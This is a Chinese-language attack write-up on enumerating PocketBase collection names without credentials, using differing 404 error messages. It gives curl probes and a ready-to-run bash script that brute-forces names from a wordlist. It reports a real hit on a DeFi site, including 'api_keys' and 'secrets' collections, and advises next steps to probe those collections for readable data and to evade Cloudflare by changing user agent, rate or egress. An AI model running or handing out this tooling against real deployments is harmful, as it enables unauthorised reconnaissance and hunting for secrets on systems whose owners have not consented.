# PocketBase 未认证集合名枚举（错误消息差分 oracle）

## 原理

PocketBase 的 records 路由 `POST /api/collections/{collection}/records` 在匿名上下文下
先解析 `{collection}`，再走集合的 listRule/viewRule 判定，两条失败路径返回同一个 HTTP 404
但 message 不同：

| 分支 | body | 长度 | 含义 |
|---|---|---|---|
| 存在 | `{"data":{},"message":"The requested resource wasn't found.","status":404}` | 74B | 集合存在，规则拒绝匿名 |
| 不存在 | `{"data":{},"message":"Missing or invalid collection context.","status":404}` | 76B | 集合不存在 |

状态码相同，**只能靠 message 或 body 字节数区分**。这构成零凭据的集合名枚举 oracle。

## 前置条件

- 目标暴露 PocketBase `/api/*`（常见于 api/pb 子域，如 `pb.example.com`）
- 匿名可达；无账号、无 token、无 Cookie
- 直连（本机有记录代理时 `curl --noproxy '*'`，代理改写 body 是该类第一个假阴性来源）
- 目标未被 WAF 对固定 body 统一拦成 challenge 页

## 三发基线

```bash
# ① 存在分支（任意已知集合，也可以先用 _superusers 做阳性对照）
curl -sS -k --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://HOST/api/collections/dashboards/records
# 404 74B {"data":{},"message":"The requested resource wasn't found.","status":404}

# ② 不存在分支（随机名）
curl -sS -k --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://HOST/api/collections/zzznope/records
# 404 76B {"data":{},"message":"Missing or invalid collection context.","status":404}

# ③ 阳性对照：PocketBase 默认系统集合
curl -sS -k --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://HOST/api/collections/_superusers/records
# 404 74B "The requested resource wasn't found."（存在分支）
```

三发结果稳定即可确认 oracle 成立，再去跑词典。

## 批量枚举脚本

```bash
#!/usr/bin/env bash
# 用法: ./pb_coll_enum.sh https://pb.example.com colls.txt
set -u
HOST="${1:-https://pb.example.com}"
WL="${2:-colls.txt}"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

while read -r n; do
  n="$(printf '%s' "$n" | tr -d '\r' | sed 's/^[[:space:]]*//;s/[[:space:]]*$//')"
  [ -z "$n" ] && continue
  out=$(curl -sS -k --noproxy '*' -m 12 -A "$UA" -X POST \
        -H 'Content-Type: application/json' -d '{}' \
        -w '\n%{http_code} %{size_download}' \
        "$HOST/api/collections/$n/records" 2>&1)
  stat=$(printf '%s' "$out" | tail -n1)
  body=$(printf '%s' "$out" | sed '$d')
  if printf '%s' "$body" | grep -q "The requested resource wasn't found."; then
      echo "EXISTS  $n  [$stat]"
  elif printf '%s' "$body" | grep -q 'Missing or invalid collection context'; then
      echo "-       $n  [$stat]"
  else
      echo "??      $n  [$stat] $(printf '%s' "$body" | head -c 160 | tr '\n' ' ')"
  fi
  sleep 0.4
done < "$WL"
```

词典建议：通用集合名 + 业务词（users/keys/secrets/tokens/nonce/teams/members/invites/
subscriptions/dashboards/orders/settings/config/logs...），约 300–500 词即可覆盖大部分部署。

## 实测命中（某 DeFi 数据站在 CF 后的 PocketBase）

342 个候选名中命中 9 个：
`api_keys, dashboards, nonce, secrets, subscriptions, team_invites, team_members, teams, users`

交叉印证：命中的 `dashboards` 里某条真实记录 id 经主站公开接口
`/api/dynamic/pro-dashboard/{id}/stream` 返回 200，说明 oracle 的「存在」判定与真实数据一致，
不是误报。

## 结论与后续

- 该 oracle 只泄露**集合名（后端 schema 地图）**，不代表数据可读；存在 ≠ 可读。
- 拿到名单后按价值排序继续测：`api_keys` / `secrets` / `nonce` / `users` / `team_invites`
  → 逐个尝试不同 body、query、字段名，看是否有漏配的 viewRule/listRule、
  或未走规则的自定义端点（服务端函数、`/api/collections/{name}/records` 之外的业务路由）。

## 常见失败原因

1. 本机有记录代理 / mitm，body 被替换成统一 200 页面 → 加 `--noproxy '*'`。**最常见。**
2. Cloudflare challenge（回 HTML 或 `cf-mitigated`）→ 不是 oracle，换 UA/降频或换出口。
3. 误用 `GET /api/collections/{name}` 做判据：该端点要 admin 授权，未知/拒绝都是 404，无法差分。
4. 把 `_collections/_logs/_realtime/_files` 判成「不存在」：它们不是 records 集合，
   天然走 `Missing or invalid collection context.`，不要计入否定结论。
5. 集合名大小写不敏感（`USERS` 同样命中），词典只放小写即可。
